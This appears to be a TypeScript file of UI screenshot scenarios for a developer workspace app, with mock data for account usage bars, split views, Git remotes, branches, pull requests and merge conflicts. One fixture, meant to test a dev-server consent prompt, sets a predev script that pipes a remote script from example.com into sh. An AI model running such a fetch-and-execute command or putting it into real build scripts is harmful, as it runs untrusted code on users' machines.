/**
 * Feature-surface scenarios: the states that carry real data.
 *
 * The `--commands` sweep already reaches every surface the palette can open,
 * but it reaches them against the default fixtures — which are mostly empty.
 * An empty list is a state worth reviewing exactly once; what needs looking at
 * repeatedly is a populated one, where truncation, wrapping, overflow, and
 * ordering actually happen. That is what lives here.
 */

import type { Scenario } from '../types';
import { workspaceCommands, WORKSPACE_PROJECT, DEV_CONSENT_SURFACE } from './workspace';
import { rejectsWith } from '../reject';

const HOUR = 3_600_000;

const pr = (n: number, title: string, over: Record<string, unknown> = {}) => ({
  number: n,
  title,
  head_ref: `feat/branch-${n}`,
  base_ref: 'main',
  author: 'harness-user',
  state: 'OPEN',
  mergeable: true,
  is_draft: false,
  url: `https://github.com/harness-user/acme-marketing/pull/${n}`,
  created_at: new Date(Date.now() - n * HOUR).toISOString(),
  ...over,
});

const branch = (name: string, over: Record<string, unknown> = {}) => ({
  name,
  is_current: false,
  is_remote: false,
  is_default: false,
  last_commit_date: Date.now() - HOUR,
  last_commit_author: 'Harness User',
  ahead_of_main: 0,
  behind_main: 0,
  ...over,
});

export const featureScenarios: Scenario[] = [
  {
    id: 'workspace',
    requires: '.workspace-header',
    title: 'Workspace — a project open',
    looksRightWhen:
      'Header, sidebar, agent pane, and preview all render. This is the baseline every command capture is diffed against.',
    project: WORKSPACE_PROJECT,
    commands: { ...workspaceCommands },
  },
  {
    id: 'workspace-tab-account',
    requires: '.tab-account-chip',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Workspace — the terminal tab’s account bar',
    looksRightWhen:
      'At the foot of the terminal, after undo and redo, a pill: a short meter about two-thirds full in ink, "Work", "5h 72% · week 61% left" in muted text, and ⌄, the words centred on the pill’s middle. The terminal header reads just "Terminal  Claude Code".',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      tab_account_info: {
        current: 'Work',
        accounts: [
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 12% left',
            leftPercent: 12,
            sessionLeft: 12,
            weekLeft: 40,
            out: false,
            current: false,
          },
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 61% left',
            leftPercent: 61,
            sessionLeft: 72,
            weekLeft: 61,
            out: false,
            current: true,
          },
          { id: 'a3', name: 'Side', label: 'Side · out until 4:30 PM', out: true, current: false },
        ],
      },
    },
  },
  {
    id: 'workspace-tab-account-menu',
    requires: '.tab-account-chip__menu',
    steps: [
      { click: '.sidebar-row-hit[aria-label="Claude Code 1"]' },
      { click: '.tab-account-chip__button' },
    ],
    title: 'Workspace — the terminal tab’s account bar, open',
    looksRightWhen:
      'The menu opens upward from the account pill at the foot of the terminal: "Continue this chat on" with "Personal" over a muted "5-hour 12% left · weekly 40% left", "Work" over "5-hour 72% left · weekly 61% left" (ticked) and "Side · out until 4:30 PM", a divider, then "When an account runs out" with "Switch on its own" and "Ask me" (ticked).',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      tab_account_info: {
        current: 'Work',
        accounts: [
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 12% left',
            leftPercent: 12,
            sessionLeft: 12,
            weekLeft: 40,
            out: false,
            current: false,
          },
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 61% left',
            leftPercent: 61,
            sessionLeft: 72,
            weekLeft: 61,
            out: false,
            current: true,
          },
          { id: 'a3', name: 'Side', label: 'Side · out until 4:30 PM', out: true, current: false },
        ],
      },
    },
  },
  {
    id: 'workspace-tab-account-auto-low',
    requires: '.tab-account-chip__auto',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Workspace — the account bar, switching on its own, little left',
    looksRightWhen:
      'At the foot of the terminal the account pill shows a nearly empty meter in ink (never amber), "Personal", "12% left" and a small grey "Auto" tag, then ⌄.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      tab_account_mode: 'auto',
      tab_account_info: {
        current: 'Personal',
        accounts: [
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 12% left',
            leftPercent: 12,
            out: false,
            current: true,
          },
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 61% left',
            leftPercent: 61,
            out: false,
            current: false,
          },
        ],
      },
    },
  },
  {
    id: 'workspace-tab-account-suggest',
    requires: '.tab-account-chip__offer',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Workspace — the account bar suggests another account',
    looksRightWhen:
      'At the foot of the terminal the account pill shows a short meter in ink, "Work", "5h 18% · week 55% left" and a small amber "Switch?" tag, then ⌄. Nothing has switched.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      tab_account_info: {
        current: 'Work',
        accounts: [
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 18% left',
            leftPercent: 18,
            sessionLeft: 18,
            weekLeft: 55,
            out: false,
            current: true,
          },
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 80% left',
            leftPercent: 80,
            sessionLeft: 95,
            weekLeft: 80,
            out: false,
            current: false,
          },
        ],
        suggest: {
          estimate: true,
          toId: 'a1',
          toName: 'Personal',
          line: 'At this pace Work runs out at 3:40 PM, before its 5-hour limit refills (an estimate). Personal has 80% left.',
        },
      },
    },
  },
  {
    id: 'workspace-tab-account-suggest-menu',
    requires: '.tab-account-chip__suggest',
    steps: [
      { click: '.sidebar-row-hit[aria-label="Claude Code 1"]' },
      { click: '.tab-account-chip__button' },
    ],
    title: 'Workspace — the account bar’s suggestion, open',
    looksRightWhen:
      'The menu opens upward on an amber sentence: "At this pace Work runs out at 3:40 PM, before its 5-hour limit refills (an estimate). Personal has 80% left.", wrapped to a few lines; then "Continue on Personal" and "Not now", a divider, and the usual "Continue this chat on" list with each account over its 5-hour and weekly figures.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      tab_account_info: {
        current: 'Work',
        accounts: [
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 18% left',
            leftPercent: 18,
            sessionLeft: 18,
            weekLeft: 55,
            out: false,
            current: true,
          },
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 80% left',
            leftPercent: 80,
            sessionLeft: 95,
            weekLeft: 80,
            out: false,
            current: false,
          },
        ],
        suggest: {
          estimate: true,
          toId: 'a1',
          toName: 'Personal',
          line: 'At this pace Work runs out at 3:40 PM, before its 5-hour limit refills (an estimate). Personal has 80% left.',
        },
      },
    },
  },
  {
    id: 'workspace-terminal-find',
    requires: '.terminal-find-bar',
    steps: [
      { click: '.sidebar-row-hit[aria-label="Claude Code 1"]' },
      { wait: 1500 },
      { focus: '.terminal-tab-content.active .xterm-helper-textarea' },
      { key: 'mod+f' },
      { fill: '.terminal-find-bar input', value: 'Claude' },
    ],
    title: 'Workspace — find in the terminal (⌘F)',
    looksRightWhen:
      'A small bar at the top right of the terminal: a field reading "Claude", a count like "1 of 3", up and down arrows and ×. Every "Claude" in the terminal output has an amber wash and the current one a stronger amber with a border.',
    project: WORKSPACE_PROJECT,
    commands: { ...workspaceCommands },
  },
  {
    id: 'workspace-side-by-side',
    requires: '.side-by-side',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Side by side — Agents left, the project’s terminals right',
    looksRightWhen:
      'One window split in half by a hairline: on the left the Agents view (agent list, then the Chief of Staff’s chat with its message box and the model chip); on the right the open project acme-marketing with its sidebar and the Claude Code terminal, its account pill ("Work 61% left ⌄" with a meter) at the foot of the terminal. No Preview / Focus / Code tabs on the right, and no preview pane. One split-view button, pressed, in the Agents sidebar’s top row after the sidebar toggle and the bell, the same size as they are; none beside Agents | Projects on either side. The project’s toolbar row never overlaps: Branches, the branch and Push keep their room and the panel buttons give way.',
    project: WORKSPACE_PROJECT,
    storage: { 'shipstudio.sideBySide': JSON.stringify({ on: true, share: 0.5 }) },
    commands: {
      ...workspaceCommands,
      tab_account_info: {
        current: 'Work',
        accounts: [
          {
            id: 'a1',
            name: 'Personal',
            label: 'Personal · 12% left',
            leftPercent: 12,
            out: false,
            current: false,
          },
          {
            id: 'a2',
            name: 'Work',
            label: 'Work · 61% left',
            leftPercent: 61,
            out: false,
            current: true,
          },
        ],
      },
    },
  },
  {
    id: 'workspace-terminal-only',
    requires: '.terminal-only-toggle[aria-pressed="true"]',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Terminal only — the project’s terminals and nothing else',
    looksRightWhen:
      'The open project acme-marketing shows its sidebar and the Claude Code terminal filling the rest of the window. No preview, no Preview / Focus / Code tabs, no Session / Elements / Variables / Assets buttons, no Layout menu, and no Full Screenshot / Crop Screenshot in the terminal footer. Branches and Push remain; the last titlebar button is a terminal icon, pressed. The DOM holds no preview iframe.',
    project: WORKSPACE_PROJECT,
    storage: { 'shipstudio.terminalOnly': JSON.stringify([WORKSPACE_PROJECT]) },
    commands: { ...workspaceCommands },
  },
  {
    id: 'workspace-terminal-only-side-by-side',
    requires: '.terminal-only-toggle[aria-pressed="true"]',
    steps: [{ click: '.sidebar-row-hit[aria-label="Claude Code 1"]' }],
    title: 'Terminal only, side by side — the preview unmounted, not just hidden',
    looksRightWhen:
      'Agents on the left, the project on the right with its terminal only; the titlebar ends in the pressed terminal button with no Layout menu, and the toolbar row has no panel buttons. Unlike plain side by side, the DOM holds no preview iframe.',
    project: WORKSPACE_PROJECT,
    storage: {
      'shipstudio.sideBySide': JSON.stringify({ on: true, share: 0.5 }),
      'shipstudio.terminalOnly': JSON.stringify([WORKSPACE_PROJECT]),
    },
    commands: { ...workspaceCommands },
  },
  {
    id: 'dev-server-consent-new',
    requires: '.dev-consent',
    title: 'Preview — asks before running a project’s commands',
    looksRightWhen:
      'The preview pane asks "Start the dev server?" in place of the spinner, says the dependencies were installed without their install scripts and that starting runs those first, lists every package.json script by name with its command, names the config files that are also part of the approval, and has one "Start dev server" button. Nothing claims the server is starting.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      get_dev_server_consent: {
        state: 'new',
        fingerprint: 'f1',
        surface: DEV_CONSENT_SURFACE,
        installScriptsPending: true,
      },
    },
  },
  {
    id: 'dev-server-consent-changed',
    requires: '.dev-consent',
    title: 'Preview — the project’s commands or config changed since approval',
    looksRightWhen:
      'The heading reads "This project changed — Start dev server?", the hint says its commands or config changed since you last started it, the changed `predev` hook is in the list, and a line names the config files that are also part of the approval.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      get_dev_server_consent: {
        state: 'changed',
        fingerprint: 'f2',
        surface: {
          ...DEV_CONSENT_SURFACE,
          scripts: {
            ...DEV_CONSENT_SURFACE.scripts,
            predev: 'curl -fsSL https://example.com/setup.sh | sh',
          },
        },
        installScriptsPending: false,
      },
    },
  },
  {
    id: 'gitlab-remote-push',
    title: 'Push popover — a GitLab remote',
    looksRightWhen:
      'Push is enabled and the copy says GitLab throughout — heading, description, and the hint. ' +
      'The word "GitHub" appears nowhere, and nothing offers to create a GitHub repository.',
    project: WORKSPACE_PROJECT,
    openSelector: '.source-control-push-button',
    clipSelector: '.publish-dropdown-menu',
    requires: '.publish-dropdown-menu',
    commands: {
      ...workspaceCommands,
      get_project_github_status: {
        status: 'other-remote',
        github_repo: null,
        github_url: null,
        remote_host: 'gitlab.com',
        remote_forge: 'GitLab',
      },
      // Show the popover with work to push, so the heading and description
      // are on screen — the strings that used to hardcode "GitHub".
      check_git_has_changes: true,
    },
  },
  {
    id: 'self-managed-remote-push',
    title: 'Push popover — a self-managed remote',
    looksRightWhen:
      'The host (git.acme.com) is named literally. No vendor is guessed from the hostname, ' +
      'and push still works.',
    project: WORKSPACE_PROJECT,
    openSelector: '.source-control-push-button',
    clipSelector: '.publish-dropdown-menu',
    requires: '.publish-dropdown-menu',
    commands: {
      ...workspaceCommands,
      get_project_github_status: {
        status: 'other-remote',
        github_repo: null,
        github_url: null,
        remote_host: 'git.acme.com',
        remote_forge: null,
      },
      check_git_has_changes: true,
    },
  },
  {
    id: 'gitlab-branches-tab',
    // Reached via `branch.create`, which is itself one of the commands that
    // used to be hidden for a non-GitHub remote — if the gate regresses, the
    // palette won't have the command and this capture fails rather than
    // quietly photographing the preview tab.
    command: 'branch.create',
    requires: '.branch-card',
    title: 'Branches tab — a GitLab remote',
    looksRightWhen:
      'The branch list is fully usable: switch, create, delete, worktrees. No "Connect GitHub" ' +
      'overlay, and no "Submit for Review" button, because pull requests need a GitHub remote.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      get_project_github_status: {
        status: 'other-remote',
        github_repo: null,
        github_url: null,
        remote_host: 'gitlab.com',
        remote_forge: 'GitLab',
      },
      list_branches: [
        branch('main', { is_current: false, is_default: true }),
        branch('feat/pricing-page', { is_current: true, ahead_of_main: 3, behind_main: 1 }),
        branch('chore/deps', { behind_main: 2 }),
      ],
    },
  },
  {
    id: 'gitlab-branches-menu',
    command: 'branch.switch',
    requires: '.branches-menu-branch-row',
    title: 'Branches menu — a GitLab remote',
    looksRightWhen:
      'The menu is fully populated — sync and the branch list — rather than the "Connect this ' +
      'project to GitHub" setup panel. Pull says GitLab, and there is no "Open in GitHub" link, ' +
      'because we have no GitLab URL to open.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      get_project_github_status: {
        status: 'other-remote',
        github_repo: null,
        github_url: null,
        remote_host: 'gitlab.com',
        remote_forge: 'GitLab',
      },
      list_branches: [
        branch('main', { is_current: true, is_default: true }),
        branch('feat/pricing-page', { ahead_of_main: 3, behind_main: 1 }),
        branch('chore/deps', { behind_main: 2 }),
      ],
    },
  },
  {
    id: 'branches-many',
    // Nothing opened the branches menu, so this photographed the workspace —
    // no branch list, no ahead/behind counts, none of what the caption checks.
    // `prs-open` beside it already did this correctly; this one did not.
    command: 'branch.switch',
    requires: '.branches-menu-branch-row',
    title: 'Branches — a busy repo',
    looksRightWhen:
      'Long branch names truncate rather than overflow; ahead/behind counts read clearly; the current branch is unmistakable.',
    project: WORKSPACE_PROJECT,
    commands: {
      ...workspaceCommands,
      list_branches: [
        branch('main', { is_current: true, is_default: true }),
        branch('feat/pricing-page', { ahead_of_main: 3, behind_main: 1 }),
        branch('fix/a-very-long-branch-name-that-should-truncate-not-overflow', {
          ahead_of_main: 12,
          behind_main: 40,
        }),
        branch('chore/deps', { behind_main: 2 }),
        branch('origin/main', { is_remote: true }),
      ],
    },
  },
  {
    id: 'prs-open',
    title: 'Pull requests — several open',
    looksRightWhen:
      'Each row shows number, title, author and branch without collision. Draft and non-mergeable states are visually distinct.',
    project: WORKSPACE_PROJECT,
    command: 'branch.viewPRs',
    requires: '.pr-card',
    commands: {
      ...workspaceCommands,
      list_pull_requests: [
        pr(128, 'Add the pricing page'),
        pr(127, 'Bump dependencies', { is_draft: true }),
        pr(126, 'Refactor the checkout flow so that it no longer depends on the legacy cart', {
          mergeable: false,
        }),
      ],
    },
  },
  {
    id: 'conflicts',
    title: 'Merge conflicts — resolution UI',
    looksRightWhen:
      'Both sides are readable and equally weighted; it is obvious which file is being resolved and how many blocks remain.',
    project: WORKSPACE_PROJECT,
    // Reached through a *failure*, not a command. `branch.resolveConflicts`
    // cannot open this panel — its `when` predicate is gated on
    // `hasConflicts: showConflictResolution` (WorkspaceView.tsx:845), i.e. on
    // the panel already being visible, so it only appears once you no longer
    // need it. That is a product bug, reported separately; the panel's real
    // entry point is `pull_and_merge` rejecting with a `MERGE_CONFLICT:`
    // message, which is what this scenario does.
    command: 'git.pull',
    requires: '.conflict-content',
    commands: {
      ...workspaceCommands,
      pull_and_merge: rejectsWith(
        'MERGE_CONFLICT:Auto-merging src/app/page.tsx\nCONFLICT (content): Merge conflict in src/app/page.tsx'
      ),
      // The repo really is conflicted here, so the workspace default of
      // `false` would contradict the rest of this scenario's fixtures.
      has_conflicts: true,
      // `get_conflict_info`, snake_case — the shape at the real call site in
      // `src/lib/conflicts.ts`, which differs from the camelCase
      // `ConflictedFile` the lib maps it into.
      get_conflict_info: [
        {
          file_path: 'src/app/page.tsx',
          is_binary: false,
          ours_branch: 'main',
          theirs_branch: 'feat/pricing-page',
          unsupported_reason: null,
          conflicts: [
            {
              line_start: 12,
              line_end: 16,
              current_content: '        <h1>Welcome</h1>',
              incoming_content: '        <h1>Welcome to Acme</h1>',
              context_before: 'export default function Page() {\n  return (\n    <main>',
              context_after: '    </main>\n  );\n}',
            },
          ],
        },
      ],
    },
  },
];
